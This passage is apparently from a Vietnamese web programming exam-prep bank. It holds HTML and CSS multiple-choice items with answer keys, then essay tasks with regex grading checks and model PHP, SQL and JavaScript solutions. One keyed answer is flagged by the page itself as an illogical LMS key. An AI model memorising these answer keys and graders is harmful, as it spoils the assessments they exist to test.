   "q": "Trên LMS, câu hỏi \"Các phần tử HTML nào là phần tử block và inline mà mặc định chưa được áp dụng hiệu ứng CSS nào khác\" được chấm đáp án nào?",
   "options": [
    "box-model",
    "`div`",
    "Cả A và B đều đúng",
    "`span`"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 21",
   "why": "LMS chấm **Cả A và B đều đúng**, và trang ghi lại như vậy.\n**Lưu ý:** đáp án này không hợp lý. Đúng ra phải là `div` (block) và `span` (inline): hai thẻ không có ý nghĩa và hầu như không có style mặc định. \"Box-model\" không phải phần tử HTML. Có thể thứ tự phương án đã bị xáo làm \"A và B\" chỉ sai chỗ. Hãy nhớ cặp **div – span**.",
   "lo": "L.O.1.2",
   "exam": 21,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 22",
   "q": "Thuộc tính CSS nào quy định cách mà một phần tử hiển thị trên trang (dạng block hay inline,...)",
   "options": [
    "`display`",
    "`border`",
    "`text-align`",
    "`z-index`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 22",
   "why": "Giá trị thường dùng: `block`, `inline`, `inline-block`, `flex`, `grid`, `none`.",
   "lo": "L.O.1.2",
   "exam": 22,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 23",
   "q": "Thuộc tính CSS nào quy định mức độ trong suốt của một phần tử",
   "options": [
    "Tất cả đều đúng",
    "`transparent`",
    "`transparency`",
    "`opacity`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 23",
   "why": "`opacity` từ 0 (trong suốt hẳn) đến 1 (rõ hẳn), áp lên **cả nội dung bên trong**. Muốn chỉ nền trong suốt thì dùng `rgba(0,0,0,0.5)`. `transparent` là một giá trị màu, không phải thuộc tính.",
   "lo": "L.O.1.2",
   "exam": 23,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 24",
   "q": "Thuộc tính CSS nào dùng để tạo underline, overline và strike through cho văn bản",
   "options": [
    "`text-format`",
    "`text-font`",
    "`text-decoration`",
    "`text-color`"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 24",
   "why": "Giá trị: `underline`, `overline`, `line-through`, `none`. Hay dùng `a { text-decoration: none; }` để bỏ gạch chân liên kết.",
   "lo": "L.O.1.2",
   "exam": 24,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 25",
   "q": "Thuộc tính CSS nào tạo hiệu ứng đổ bóng cho văn bản",
   "options": [
    "`text-shadow`",
    "`text-format`",
    "`text-decoration-shadow`",
    "`text-effect`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 25",
   "why": "`text-shadow: 2px 2px 4px gray;` (ngang, dọc, độ mờ, màu). Đổ bóng cho **hộp** thì dùng `box-shadow`.",
   "lo": "L.O.1.2",
   "exam": 25,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 26",
   "q": "Thuộc tính CSS nào điều chỉnh khoảng cách giữa các từ trong một văn bản",
   "options": [
    "`spacing`",
    "`word-spacing`",
    "`text-space`",
    "`white-space`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 26",
   "why": "`word-spacing` giữa các **từ**, `letter-spacing` giữa các **chữ cái**, `line-height` giữa các **dòng**.",
   "lo": "L.O.1.2",
   "exam": 26,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 27",
   "q": "Trong ngôn ngữ CSS, comment được viết theo cú pháp",
   "options": [
    "`/* A Comment */`",
    "`// A Comment //`",
    "`<' A Comment'>`",
    "`/ A Comment /`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 27",
   "why": "CSS chỉ có `/* */`. HTML dùng `<!-- -->`. JS có `//` và `/* */`. PHP có `//`, `#` và `/* */`.",
   "lo": "L.O.1.2",
   "exam": 27,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 28",
   "q": "Mặc định giá trị của thuộc tính `position` trong CSS là",
   "options": [
    "Absolute",
    "Static",
    "Inherit",
    "Fixed"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 28",
   "why": "`static` là nằm theo luồng bình thường, các thuộc tính `top`, `left`, `z-index` không có tác dụng.",
   "lo": "L.O.1.2",
   "exam": 28,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 29",
   "q": "Đoạn mã CSS3 sau đây có tác dụng gì?\n```css\n@media only screen and (max-width: 500px) {\n  body { background-color: lightblue; }\n}\n```",
   "options": [
    "Nếu cửa sổ trình duyệt lớn hơn 500px, màu nền chuyển thành lightblue",
    "Nếu cửa sổ trình duyệt nhỏ hơn 500px, màu nền chuyển thành lightblue",
    "Màu nền luôn chuyển thành lightblue",
    "Không có hiệu ứng nào được áp dụng"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 29",
   "why": "`max-width: 500px` là **tối đa** 500px (tính cả đúng 500px). `min-width: 500px` là **từ** 500px trở lên.",
   "lo": "L.O.1.2",
   "exam": 29,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 30",
   "q": "Đoạn mã HTML nào thực hiện việc thêm màu nền cho trang web?",
   "options": [
    "`<body style=\"color:yellow;\">`",
    "`<body style=\"background-color:yellow;\">`",
    "`<body bg=\"yellow\">`",
    "`<background>yellow</background>`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 30",
   "why": "`color` đổi màu chữ. Đáp án câu 30–39 do trang giải vì tệp câu hỏi bổ sung không kèm đáp án.",
   "lo": "L.O.1.2",
   "exam": 30,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 31",
   "q": "Thẻ HTML nào dùng để chèn hình ảnh vào trang web?",
   "options": [
    "`<img src=\"image.gif\">`",
    "`<image src=\"image.gif\">`",
    "`<img href=\"image.gif\">`",
    "`<img>image.gif</img>`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 31",
   "why": "Thẻ đúng là `img` với `src`. `img` là phần tử rỗng nên không có nội dung và thẻ đóng.",
   "lo": "L.O.1.2",
   "exam": 31,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 32",
   "q": "Phần tử HTML nào đúng nhất cho định dạng tiêu đề lớn nhất?",
   "options": [
    "`<h1>`",
    "`<head>`",
    "`<heading>`",
    "`<h6>`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 32",
   "why": "`<h1>` lớn nhất, `<h6>` nhỏ nhất. `<head>` chứa thông tin của trang, không hiển thị.",
   "lo": "L.O.1.2",
   "exam": 32,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 33",
   "q": "Đoạn HTML nào là đúng để tạo một liên kết?",
   "options": [
    "`<a href=\"http://www.timoday.edu.vn\">Tìm ở đây</a>`",
    "`<a name=\"http://www.timoday.edu.vn\">Tìm ở đây</a>`",
    "`<a url=\"http://www.timoday.edu.vn\">Tìm ở đây</a>`",
    "`<a>http://www.timoday.edu.vn</a>`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 33",
   "why": "Địa chỉ đặt trong `href`. Thiếu `href` thì thẻ `<a>` chỉ là chữ thường, không bấm được.",
   "lo": "L.O.1.2",
   "exam": 33,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 34",
   "q": "Những phần tử HTML nào dùng để định nghĩa cấu trúc của bảng?",
   "options": [
    "`<table><tr><td>`",
    "`<table><tr><tt>`",
    "`<table><head><tfoot>`",
    "`<thead><body><tr>`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 34",
   "why": "`table` (bảng) → `tr` (hàng) → `td` (ô dữ liệu) hoặc `th` (ô tiêu đề). Nhóm hàng: `thead`, `tbody`, `tfoot`.",
   "lo": "L.O.1.2",
   "exam": 34,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 35",
   "q": "Phần tử HTML nào định nghĩa dữ liệu sẽ hiển thị trên thanh tiêu đề của tài liệu?",
   "options": [
    "`<meta>`",
    "`<title>`",
    "`<head>`",
    "Tất cả đều sai"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 35",
   "why": "`<title>` hiện trên tab trình duyệt và là dòng tiêu đề trên trang kết quả tìm kiếm.",
   "lo": "L.O.1.2",
   "exam": 35,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 36",
   "q": "Cách nào mở một liên kết trong một tab mới hoặc một cửa sổ mới?",
   "options": [
    "`<a href=\"url\" target=\"new\">`",
    "`<a href=\"url\" new>`",
    "`<a href=\"url\" target=\"_blank\">`",
    "Tất cả đều sai"
   ],
   "key": [
    2
   ],
   "source": "Đề KT chương, câu 36",
   "why": "Từ khóa chuẩn là `_blank`, có dấu gạch dưới. `target=\"new\"` tạo một cửa sổ **tên là \"new\"**, các liên kết sau sẽ dùng lại cửa sổ đó nên không đúng nhất.",
   "lo": "L.O.1.2",
   "exam": 36,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 37",
   "q": "Thẻ HTML nào tạo ra một danh sách đổ xuống (drop-down list)?",
   "options": [
    "`<select>`",
    "`<input type=\"list\">`",
    "`<list>`",
    "`<input type=\"dropdown\">`"
   ],
   "key": [
    0
   ],
   "source": "Đề KT chương, câu 37",
   "why": "`<select>` chứa các `<option>`. Thêm thuộc tính `selected` vào một `<option>` để chọn sẵn.",
   "lo": "L.O.1.2",
   "exam": 37,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 38",
   "q": "Phần tử HTML nào thực hiện xuống dòng mới?",
   "options": [
    "`<lb>`",
    "`<br>`",
    "`<break>`",
    "`<p>`"
   ],
   "key": [
    1
   ],
   "source": "Đề KT chương, câu 38",
   "why": "`<br>` xuống dòng trong cùng đoạn. `<p>` tạo đoạn mới, có khoảng cách trên dưới.",
   "lo": "L.O.1.2",
   "exam": 38,
   "ex": "tests"
  },
  {
   "section": "KT chương · Câu 39",
   "q": "Thẻ HTML nào tạo ra một checkbox?",
   "options": [
    "`<check>`",
    "`<input type=\"check\">`",
    "`<checkbox>`",
    "`<input type=\"checkbox\">`"
   ],
   "key": [
    3
   ],
   "source": "Đề KT chương, câu 39",
   "why": "Muốn nhận nhiều checkbox cùng nhóm trong PHP thì đặt `name=\"sothich[]\"`, `$_POST['sothich']` sẽ là một mảng.",
   "lo": "L.O.1.2",
   "exam": 39,
   "ex": "tests"
  }
 ],
 "essays": [
  {
   "id": "db-list",
   "group": "Ưu tiên – 3 câu tự luận của đề HK251",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Kết nối MySQL và hiện bảng products",
   "source": "Đề HK251 câu 31; Lab 03, phần 2 bài 2–3a",
   "prompt": "Bảng `products` có các cột `id`, `name`, `price` trong CSDL `shop`. Viết chương trình PHP:\n1. Kết nối MySQL (tự đặt tham số), báo lỗi nếu thất bại.\n2. Lấy **mọi** dòng của bảng.\n3. Hiện trong bảng HTML **có viền**, mỗi hàng gồm ID, tên, giá.\nĐây là câu tự luận của đề năm ngoái, hãy tập viết tay trong 10 phút.",
   "checks": [
    {
     "t": "Kết nối bằng `mysqli_connect`, `new mysqli` hoặc PDO",
     "r": "mysqli_connect|new\\s+mysqli|new\\s+PDO"
    },
    {
     "t": "Báo lỗi khi kết nối thất bại",
     "r": "die\\(|connect_error|catch"
    },
    {
     "t": "Câu lệnh `SELECT ... FROM products`",
     "r": "select[\\s\\S]*from\\s+products"
    },
    {
     "t": "Chạy truy vấn",
     "r": "mysqli_query|->query\\(|->execute\\("
    },
    {
     "t": "Lặp `while` với `fetch_assoc` (hoặc `foreach`)",
     "r": "while\\s*\\([^)]*fetch|foreach"
    },
    {
     "t": "Bảng có viền",
     "r": "<table[^>]*border|border\\s*:"
    },
    {
     "t": "Hàng tiêu đề `<th>`",
     "r": "<th"
    },
    {
     "t": "In ra bằng `htmlspecialchars`",
     "r": "htmlspecialchars"
    },
    {
     "t": "Đóng kết nối",
     "r": "mysqli_close|->close\\(|=\\s*null"
    }
   ],
   "files": [
    {
     "name": "list.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\nif (!$conn) {\n    die(\"Kết nối thất bại: \" . mysqli_connect_error());\n}\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$sql = \"SELECT id, name, price FROM products\";\n$result = mysqli_query($conn, $sql);\nif (!$result) {\n    die(\"Lỗi truy vấn: \" . mysqli_error($conn));\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Sản phẩm</title></head>\n<body>\n  <table border=\"1\">\n    <tr><th>ID</th><th>Tên sản phẩm</th><th>Giá</th></tr>\n    <?php while ($row = mysqli_fetch_assoc($result)) { ?>\n      <tr>\n        <td><?= $row[\"id\"] ?></td>\n        <td><?= htmlspecialchars($row[\"name\"]) ?></td>\n        <td><?= $row[\"price\"] ?></td>\n      </tr>\n    <?php } ?>\n  </table>\n</body>\n</html>\n<?php mysqli_close($conn); ?>"
    }
   ],
   "expect": "Bảng có hàng tiêu đề ID, Tên sản phẩm, Giá và mỗi sản phẩm một hàng.",
   "why": "**Khung 4 bước phải thuộc:**\n1. Kết nối: `mysqli_connect(host, user, pass, db)`\n2. Truy vấn: `mysqli_query($conn, $sql)`\n3. Lặp lấy từng dòng: `while ($row = mysqli_fetch_assoc($result))`\n4. Đóng: `mysqli_close($conn)`\nTừ PHP 8.1, kết nối thất bại sẽ ném exception thay vì trả về `false`. Khi thi, viết `if (!$conn) die(...)` như slide là đủ.\nBarem các năm: kết nối 0,5 điểm, lấy dữ liệu và hiện ra 0,5 điểm.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "get-post",
   "group": "Ưu tiên – 3 câu tự luận của đề HK251",
   "lo": "L.O.2.2",
   "kind": "php",
   "title": "GET và POST: giải thích và minh họa",
   "source": "Đề HK251 câu 32",
   "prompt": "Giải thích khác biệt giữa GET và POST trong HTML form. Khi nào dùng mỗi loại? Viết ví dụ ngắn HTML và PHP cho thấy dữ liệu được gửi và nhận thế nào.\nViết phần giải thích vào ô đầu, mã vào ô sau.",
   "checks": [
    {
     "t": "GET đưa dữ liệu lên URL sau dấu `?`",
     "r": "url|\\?"
    },
    {
     "t": "POST đặt dữ liệu trong body",
     "r": "body|thân"
    },
    {
     "t": "Độ dài: GET bị giới hạn, POST gần như không",
     "r": "giới hạn|dài"
    },
    {
     "t": "Bảo mật: POST kín hơn nhưng vẫn cần HTTPS",
     "r": "https|bảo mật|mật khẩu"
    },
    {
     "t": "GET bookmark hoặc cache được",
     "r": "bookmark|cache|chia sẻ|lưu dấu"
    },
    {
     "t": "Khi nào dùng: GET cho tìm kiếm, POST cho thay đổi dữ liệu",
     "r": "tìm kiếm[\\s\\S]*|đăng nhập"
    },
    {
     "t": "Form `method=\"get\"` và `$_GET`",
     "r": "method=[\"']get[\"'][\\s\\S]*\\$_GET|\\$_GET[\\s\\S]*method=[\"']get"
    },
    {
     "t": "Form `method=\"post\"` và `$_POST`",
     "r": "method=[\"']post[\"'][\\s\\S]*\\$_POST|\\$_POST[\\s\\S]*method=[\"']post"
    }
   ],
   "files": [
    {
     "name": "giai-thich.txt",
     "code": "GET: dữ liệu nối vào URL sau dấu ?, dạng trang.php?q=an&page=2.\n- Nhìn thấy được, lưu vào lịch sử, bookmark và chia sẻ được, có thể cache.\n- Bị giới hạn độ dài URL. Chỉ gửi văn bản.\n- Dùng khi CHỈ ĐỌC dữ liệu: tìm kiếm, lọc, phân trang.\n\nPOST: dữ liệu nằm trong body của HTTP request.\n- Không hiện trên URL, không bookmark được, tải lại trang thì trình duyệt hỏi gửi lại.\n- Gửi được nhiều dữ liệu và upload tệp.\n- Dùng khi THAY ĐỔI dữ liệu hoặc dữ liệu nhạy cảm: đăng nhập, đăng ký, thêm, xóa.\n\nPOST không tự mã hóa: vẫn cần HTTPS để an toàn trên đường truyền."
    },
    {
     "name": "demo.php",
     "code": "<form method=\"get\" action=\"demo.php\">\n  Từ khóa: <input type=\"text\" name=\"q\">\n  <button type=\"submit\">Tìm</button>\n</form>\n\n<form method=\"post\" action=\"demo.php\">\n  Tên đăng nhập: <input type=\"text\" name=\"user\">\n  Mật khẩu: <input type=\"password\" name=\"pw\">\n  <button type=\"submit\">Đăng nhập</button>\n</form>\n\n<?php\nif (isset($_GET[\"q\"])) {\n    // URL lúc này: demo.php?q=...\n    echo \"Bạn tìm: \" . htmlspecialchars($_GET[\"q\"]);\n}\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    echo \"Xin chào \" . htmlspecialchars($_POST[\"user\"] ?? \"\");\n}\n?>"
    }
   ],
   "expect": "Trả lời đủ: vị trí dữ liệu, giới hạn, bảo mật, bookmark/cache, khi nào dùng; và 2 form kèm mã nhận `$_GET`, `$_POST`.",
   "why": "Nên trình bày thành từng cặp ý để người chấm dễ cho điểm. Ý **\"POST không tự mã hóa\"** hay bị viết sai.\nRequest GET gửi đi trông như sau:\n```text\nGET /demo.php?q=an HTTP/1.1\n```\nRequest POST:\n```text\nPOST /demo.php HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\n\nuser=an&pw=123\n```",
   "lang": [
    "HTML",
    "PHP",
    "Lý thuyết"
   ]
  },
  {
   "id": "mvc",
   "group": "Ưu tiên – 3 câu tự luận của đề HK251",
   "lo": "L.O.2.3",
   "kind": "php",
   "title": "Kiến trúc MVC: giải thích và ví dụ",
   "source": "Đề HK251 câu 33; slide PHP – MVC",
   "prompt": "Giải thích kiến trúc MVC trong ứng dụng web, vai trò của từng thành phần. Viết ví dụ PHP nhỏ: `index.php?id=1` hiện một cuốn sách, không có `id` thì hiện danh sách.",
   "checks": [
    {
     "t": "Model: dữ liệu và nghiệp vụ",
     "r": "model"
    },
    {
     "t": "View: hiển thị",
     "r": "view"
    },
    {
     "t": "Controller: nhận request, gọi Model, chọn View",
     "r": "controller"
    },
    {
     "t": "Nêu luồng xử lý",
     "r": "request|yêu cầu|luồng"
    },
    {
     "t": "Nêu lợi ích (dễ bảo trì, chia việc, dùng lại)",
     "r": "bảo trì|tái sử dụng|dùng lại|kiểm thử"
    },
    {
     "t": "Controller tạo Model bằng `new`",
     "r": "new\\s+\\w*Model"
    },
    {
     "t": "Controller nạp View bằng `include`",
     "r": "include|require"
    },
    {
     "t": "Controller đọc `$_GET`",
     "r": "\\$_GET"
    }
   ],
   "files": [
    {
     "name": "giai-thich.txt",
     "code": "MVC chia ứng dụng thành 3 phần:\n- Model: quản lý dữ liệu và quy tắc nghiệp vụ, làm việc với CSDL. Không chứa HTML.\n- View: hiển thị dữ liệu được đưa cho nó. Không truy vấn CSDL.\n- Controller: nhận request, gọi Model lấy dữ liệu, chọn View để trả về.\n\nLuồng: Trình duyệt -> index.php -> Controller -> Model -> Controller -> View -> Trình duyệt.\n\nLợi ích: dễ bảo trì, đổi giao diện không ảnh hưởng dữ liệu; nhiều người làm song song; Model dùng lại được cho nhiều View; dễ kiểm thử.\nNhược điểm: nhiều tệp, hơi rườm rà với trang rất nhỏ."
    },
    {
     "name": "BookModel.php",
     "code": "<?php\nclass BookModel {\n    private $books = array(\n        1 => array(\"title\" => \"Jungle Book\", \"author\" => \"R. Kipling\"),\n        2 => array(\"title\" => \"Moonwalker\", \"author\" => \"J. Walker\")\n    );\n    public function getAll() { return $this->books; }\n    public function getOne($id) { return $this->books[$id] ?? null; }\n}"
    },
    {
     "name": "BookController.php",
     "code": "<?php\nrequire_once \"BookModel.php\";\nclass BookController {\n    private $model;\n    public function __construct() { $this->model = new BookModel(); }\n    public function run() {\n        if (isset($_GET[\"id\"])) {\n            $book = $this->model->getOne((int)$_GET[\"id\"]);\n            include \"view_detail.php\";\n        } else {\n            $books = $this->model->getAll();\n            include \"view_list.php\";\n        }\n    }\n}"
    },
    {
     "name": "view_list.php",
     "code": "<ul>\n<?php foreach ($books as $id => $b): ?>\n  <li><a href=\"index.php?id=<?= $id ?>\"><?= htmlspecialchars($b[\"title\"]) ?></a></li>\n<?php endforeach; ?>\n</ul>"
    },
    {
     "name": "view_detail.php",
     "code": "<?php if ($book): ?>\n  <h1><?= htmlspecialchars($book[\"title\"]) ?></h1>\n  <p>Tác giả: <?= htmlspecialchars($book[\"author\"]) ?></p>\n<?php else: ?>\n  <p>Không tìm thấy sách.</p>\n<?php endif; ?>"
    },
    {
     "name": "index.php",
     "code": "<?php\nrequire_once \"BookController.php\";\n(new BookController())->run();"
    }
   ],
   "expect": "Nêu đủ 3 vai trò, luồng xử lý và lợi ích. Mã gồm Model, View, Controller và index.php.",
   "why": "Slide lưu dữ liệu sẵn trong Model để minh họa, bài thật thì Model chạy câu SQL.\nBiến `$books` tạo trong Controller dùng được trong View, vì `include` chạy tệp trong **cùng phạm vi** với hàm đang gọi.",
   "lang": [
    "PHP",
    "Lý thuyết"
   ]
  },
  {
   "id": "full-contact",
   "group": "Phối hợp nhiều ngôn ngữ",
   "lo": "L.O.4.1",
   "kind": "php",
   "title": "Một yêu cầu, năm ngôn ngữ: form liên hệ",
   "source": "Bài tổng hợp (tự soạn)",
   "prompt": "Viết chức năng \"Liên hệ\" hoàn chỉnh:\n1. **SQL:** tạo bảng `contacts` gồm id tự tăng, name, email, message, created_at (mặc định là lúc thêm).\n2. **HTML:** form POST gồm họ tên, email, nội dung, nút Gửi.\n3. **CSS:** form rộng 400px nằm giữa trang; ô nhập rộng 100%.\n4. **JavaScript:** không cho gửi nếu có ô trống, hiện `alert`.\n5. **PHP:** kiểm tra lại dữ liệu, lưu vào CSDL `shop`, hiện \"Đã gửi\" hoặc \"Lỗi dữ liệu\".",
   "checks": [
    {
     "t": "SQL: `CREATE TABLE contacts` có khóa chính tự tăng",
     "r": "create\\s+table\\s+contacts[\\s\\S]*auto_increment"
    },
    {
     "t": "HTML: form `method=\"post\"`, ô nhập có `name`",
     "r": "<form[^>]*method=[\"']post[\"'][\\s\\S]*name="
    },
    {
     "t": "CSS: rộng 400px và canh giữa",
     "r": "400px[\\s\\S]*auto|auto[\\s\\S]*400px"
    },
    {
     "t": "JS: chặn gửi bằng `preventDefault` hoặc `return false`",
     "r": "preventDefault|return false"
    },
    {
     "t": "PHP: kiểm tra lại ở server",
     "r": "\\$_POST[\\s\\S]*(FILTER_VALIDATE_EMAIL|==\\s*[\"']{2})"
    },
    {
     "t": "PHP: prepared statement với `INSERT`",
     "r": "prepare\\([\\s\\S]*insert\\s+into\\s+contacts"
    },
    {
     "t": "Hiện hai thông báo",
     "r": "(?=[\\s\\S]*Đã gửi)(?=[\\s\\S]*Lỗi dữ liệu)"
    }
   ],
   "files": [
    {
     "name": "contacts.sql",
     "code": "CREATE TABLE contacts (\n  id INT AUTO_INCREMENT PRIMARY KEY,\n  name VARCHAR(50) NOT NULL,\n  email VARCHAR(100) NOT NULL,\n  message TEXT NOT NULL,\n  created_at DATETIME DEFAULT CURRENT_TIMESTAMP\n);"
    },
    {
     "name": "contact.php",
     "code": "<?php\n$msg = \"\";\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $name    = trim($_POST[\"name\"] ?? \"\");\n    $email   = trim($_POST[\"email\"] ?? \"\");\n    $message = trim($_POST[\"message\"] ?? \"\");\n\n    if ($name == \"\" || $message == \"\" || !filter_var($email, FILTER_VALIDATE_EMAIL)) {\n        $msg = \"Lỗi dữ liệu\";\n    } else {\n        $conn = mysqli_connect(\"localhost\", \"root\", \"\", \"shop\");\n        if (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\n        mysqli_set_charset($conn, \"utf8mb4\");\n        $st = $conn->prepare(\"INSERT INTO contacts (name, email, message) VALUES (?, ?, ?)\");\n        $st->bind_param(\"sss\", $name, $email, $message);\n        $st->execute();\n        $msg = \"Đã gửi\";\n    }\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Liên hệ</title>\n  <link rel=\"stylesheet\" href=\"style.css\">\n</head>\n<body>\n  <form id=\"f\" method=\"post\" action=\"contact.php\">\n    <h2>Liên hệ</h2>\n    <p><?= $msg ?></p>\n    <label for=\"name\">Họ tên</label>\n    <input type=\"text\" id=\"name\" name=\"name\">\n    <label for=\"email\">Email</label>\n    <input type=\"text\" id=\"email\" name=\"email\">\n    <label for=\"message\">Nội dung</label>\n    <textarea id=\"message\" name=\"message\" rows=\"4\"></textarea>\n    <button type=\"submit\">Gửi</button>\n  </form>\n  <script src=\"script.js\"></script>\n</body>\n</html>"
    },
    {
     "name": "style.css",
     "code": "* { box-sizing: border-box; }\nform { width: 400px; margin: 0 auto; }\ninput, textarea { width: 100%; padding: 6px; margin-bottom: 10px; }"
    },
    {
     "name": "script.js",
     "code": "var f = document.getElementById(\"f\");\nf.addEventListener(\"submit\", function (e) {\n  if (f.elements[\"name\"].value.trim() === \"\" ||\n      f.elements[\"email\"].value.trim() === \"\" ||\n      f.elements[\"message\"].value.trim() === \"\") {\n    e.preventDefault();\n    alert(\"Vui lòng nhập đủ thông tin\");\n  }\n});"
    }
   ],
   "expect": "Bỏ trống ô → alert, form không gửi. Email sai → \"Lỗi dữ liệu\". Hợp lệ → thêm một dòng, hiện \"Đã gửi\".",
   "why": "**Mỗi ngôn ngữ một việc:**\n• SQL: nơi chứa dữ liệu.\n• HTML: cấu trúc và ô nhập.\n• CSS: hình thức.\n• JavaScript: phản hồi ngay cho người dùng.\n• PHP: kiểm tra **bắt buộc** và lưu.\n**Bẫy:** với ô có `name=\"name\"`, viết `f.name` dễ nhầm với thuộc tính `name` của chính form. Dùng `f.elements[\"name\"]` cho chắc.\nKhi thi, viết tên tệp phía trên mỗi đoạn mã để người chấm dễ theo dõi.",
   "lang": [
    "HTML",
    "CSS",
    "JavaScript",
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "cart-session",
   "group": "Phối hợp nhiều ngôn ngữ",
   "lo": "L.O.2.2",
   "kind": "php",
   "title": "Giỏ hàng bằng session",
   "source": "Bài tổng hợp (tự soạn)",
   "prompt": "Viết `cart.php` quản lý giỏ hàng trong `$_SESSION[\"cart\"]` dạng `mã sản phẩm => số lượng`:\n1. Có sẵn mảng 3 sản phẩm: mã, tên, giá. Mỗi sản phẩm có nút \"Thêm vào giỏ\" (POST).\n2. Thêm lần nữa thì tăng số lượng.\n3. Hiện bảng giỏ hàng: tên, số lượng, thành tiền, nút Xóa; dòng cuối là **tổng tiền**.",
   "checks": [
    {
     "t": "`session_start()` đầu tệp",
     "r": "^\\s*<\\?php[\\s\\S]*session_start"
    },
    {
     "t": "Khởi tạo giỏ hàng",
     "r": "\\$_SESSION\\[[\"']cart[\"']\\]\\s*(\\?\\?)?="
    },
    {
     "t": "Tăng số lượng",
     "r": "\\+\\s*1|\\+\\+"
    },
    {
     "t": "Kiểm tra mã sản phẩm có tồn tại",
     "r": "isset\\(\\s*\\$\\w+\\[|array_key_exists"
    },
    {
     "t": "Xóa bằng `unset`",
     "r": "unset\\(\\s*\\$_SESSION"
    },
    {
     "t": "Tính tổng trong vòng lặp",
     "r": "\\+=[\\s\\S]*\\*|\\*[\\s\\S]*\\+="
    },
    {
     "t": "Chuyển hướng sau POST",
     "r": "header\\(\\s*[\"']Location"
    }
   ],
   "files": [
    {
     "name": "cart.php",
     "code": "<?php\nsession_start();\n$sp = array(\n    1 => array(\"ten\" => \"Bút\", \"gia\" => 5000),\n    2 => array(\"ten\" => \"Vở\", \"gia\" => 12000),\n    3 => array(\"ten\" => \"Thước\", \"gia\" => 8000)\n);\nif (!isset($_SESSION[\"cart\"])) {\n    $_SESSION[\"cart\"] = array();\n}\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $id = (int)($_POST[\"id\"] ?? 0);\n    if (isset($_POST[\"them\"]) && isset($sp[$id])) {\n        $_SESSION[\"cart\"][$id] = ($_SESSION[\"cart\"][$id] ?? 0) + 1;\n    }\n    if (isset($_POST[\"xoa\"])) {\n        unset($_SESSION[\"cart\"][$id]);\n    }\n    header(\"Location: cart.php\");\n    exit;\n}\n$tong = 0;\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Giỏ hàng</title></head>\n<body>\n  <?php foreach ($sp as $id => $p): ?>\n    <form method=\"post\">\n      <?= $p[\"ten\"] ?> - <?= $p[\"gia\"] ?>\n      <input type=\"hidden\" name=\"id\" value=\"<?= $id ?>\">\n      <button name=\"them\" value=\"1\">Thêm vào giỏ</button>\n    </form>\n  <?php endforeach; ?>\n\n  <table border=\"1\">\n    <tr><th>Tên</th><th>Số lượng</th><th>Thành tiền</th><th></th></tr>\n    <?php foreach ($_SESSION[\"cart\"] as $id => $sl):\n        $tien = $sp[$id][\"gia\"] * $sl;\n        $tong += $tien; ?>\n      <tr>\n        <td><?= $sp[$id][\"ten\"] ?></td><td><?= $sl ?></td><td><?= $tien ?></td>\n        <td>\n          <form method=\"post\">\n            <input type=\"hidden\" name=\"id\" value=\"<?= $id ?>\">\n            <button name=\"xoa\" value=\"1\">Xóa</button>\n          </form>\n        </td>\n      </tr>\n    <?php endforeach; ?>\n    <tr><td colspan=\"4\">Tổng: <?= $tong ?></td></tr>\n  </table>\n</body>\n</html>"
    }
   ],
   "expect": "Thêm Bút (5000) hai lần và Vở (12000) một lần → Bút 2 – 10000; Vở 1 – 12000; Tổng: 22000.",
   "why": "Dùng **mã sản phẩm làm khóa** nên thêm trùng chỉ cần tăng số lượng, không phải tìm.\nGiá luôn lấy từ server (`$sp` hoặc CSDL), không nhận giá từ form, vì người dùng sửa được ô ẩn.",
   "lang": [
    "PHP"
   ]
  },
  {
   "id": "sql-schema",
   "group": "SQL",
   "lo": "L.O.3.1",
   "kind": "php",
   "title": "Thiết kế CSDL bán hàng",
   "source": "Đề cương L.O.3.1; bài tập lớn",
